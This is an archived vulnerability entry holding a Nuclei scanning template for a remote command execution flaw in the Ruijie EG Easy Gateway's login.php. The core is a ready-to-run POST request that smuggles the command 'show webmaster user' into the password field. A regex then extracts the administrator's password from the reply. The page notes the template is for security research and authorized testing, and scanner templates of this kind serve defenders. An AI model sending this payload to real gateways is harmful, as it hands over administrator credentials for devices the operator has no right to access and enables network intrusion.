---
title: 'ruijie-eg-login-rce: Ruijie EG Easy Gateway - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: Ruijie EG Easy Gateway
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-eg-login-rce.yaml
biupoc_url: https://poc.biu.life/ti/Wy8A6dujc6OmsoWiDa0t1lqlQsZCZNXLJ7YPQEpz9JyTZgvwrOky5yw-AnlcklsY_Y7R-RC9iNkWH-FavnEIsH8JROtpiiQkZ37Ji1yYuK7cueo6Lv7cUozagQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-eg-login-rce.yaml
- https://cve.imfht.com/poc_detail/52f646bda0504fb2e4bdbb468fc3ae8882db5e72
- https://cve.imfht.com/poc_detail/52f646bda0504fb2e4bdbb468fc3ae8882db5e72?lang=en
- https://github.com/emadshanab/Goby_POC10/blob/main/README.md
- https://vuldb.com/submit/300368
- https://github.com/SleepingBag945/dddd/releases
---

# ruijie-eg-login-rce: Ruijie EG Easy Gateway - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Wy8A6dujc6OmsoWiDa0t1lqlQsZCZNXLJ7YPQEpz9JyTZgvwrOky5yw-AnlcklsY_Y7R-RC9iNkWH-FavnEIsH8JROtpiiQkZ37Ji1yYuK7cueo6Lv7cUozagQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruijie EG Easy Gateway
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ruijie EG Easy Gateway login.php has remote commmand execution vulnerability, which can lead to the disclosure of administrator account and password.

## PoC

```yaml
id: ruijie-eg-login-rce

info:
  name: Ruijie EG Easy Gateway - Remote Command Execution
  author: pikpikcu,pdteam
  severity: critical
  description: Ruijie EG Easy Gateway login.php has remote commmand execution vulnerability, which can lead to the disclosure of administrator account and password.
  reference:
    - http://wiki.peiqi.tech/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7EG%E6%98%93%E7%BD%91%E5%85%B3%20%E7%AE%A1%E7%90%86%E5%91%98%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.html
    - https://www.ruijienetworks.com
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 1
    zoomeye-query: app="锐捷 EG 易网关"
  tags: ruijie,rce,vuln

http:
  - raw:
      - |
        POST /login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username=admin&password=admin?show+webmaster+user

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"data":'
          - '"status":1'
          - 'admin'
        condition: and
        part: body

      - type: word
        words:
          - 'text/json'
        part: header

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        group: 1
        regex:
          - 'admin ([a-zA-Z0-9#@]+)",'
# digest: 4b0a00483046022100ecc152e8f225dda35bff9784d3a4c9dfc447219906fb9eb6ed0093d5d53ffe89022100fb3ca2b6e2c3c7eb11ab5bbfb078fe1e3f37109b872e2a0af4b0c46868e78b6e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ruijie-eg-login-rce-ruijie-eg-easy-gateway-remote-command-execution.yaml`](../../pocs/2025/2025_ruijie-eg-login-rce-ruijie-eg-easy-gateway-remote-command-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-eg-login-rce.yaml
- https://cve.imfht.com/poc_detail/52f646bda0504fb2e4bdbb468fc3ae8882db5e72
- https://cve.imfht.com/poc_detail/52f646bda0504fb2e4bdbb468fc3ae8882db5e72?lang=en
- https://github.com/emadshanab/Goby_POC10/blob/main/README.md
- https://vuldb.com/submit/300368
- https://github.com/SleepingBag945/dddd/releases
